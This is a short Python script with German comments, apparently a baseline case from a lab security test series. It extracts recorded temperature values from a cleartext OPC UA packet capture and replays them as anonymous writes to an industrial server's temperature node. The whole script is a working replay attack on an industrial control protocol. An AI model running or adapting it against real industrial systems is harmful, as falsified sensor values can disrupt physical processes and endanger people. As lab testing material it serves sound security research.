#!/usr/bin/env python3
# TF09 Baseline - Replay aufgezeichneter Sensorwerte (läuft auf Kali, Angreifer .20)
# 1) Sensorwerte aus dem TF07-Mitschnitt holen (WriteRequests von .31)
# 2) genau diese Werte erneut an den Server schreiben (SecurityMode None, anonym)
import asyncio, subprocess
from asyncua import Client, ua

PCAP = "/vagrant/opcua_baseline_cleartext.pcapng"
URL  = "opc.tcp://192.168.56.40:4840/lab/"
NODE = "ns=2;i=2"                      # Machine/Temperature

out = subprocess.run(["tshark", "-r", PCAP,
                      "-Y", "ip.src==192.168.56.31 && opcua.Double",
                      "-T", "fields", "-e", "opcua.Double"],
                     capture_output=True, text=True, check=True).stdout
vals = [float(v) for v in out.split()][:10]   # die ersten 10 aufgezeichneten Werte
print("aus Mitschnitt:", vals)

async def main():
    async with Client(URL) as c:
        node = c.get_node(NODE)
        for v in vals:
            await node.write_value(v, ua.VariantType.Double)
            print("replayed:", v)
            await asyncio.sleep(2)

asyncio.run(main())
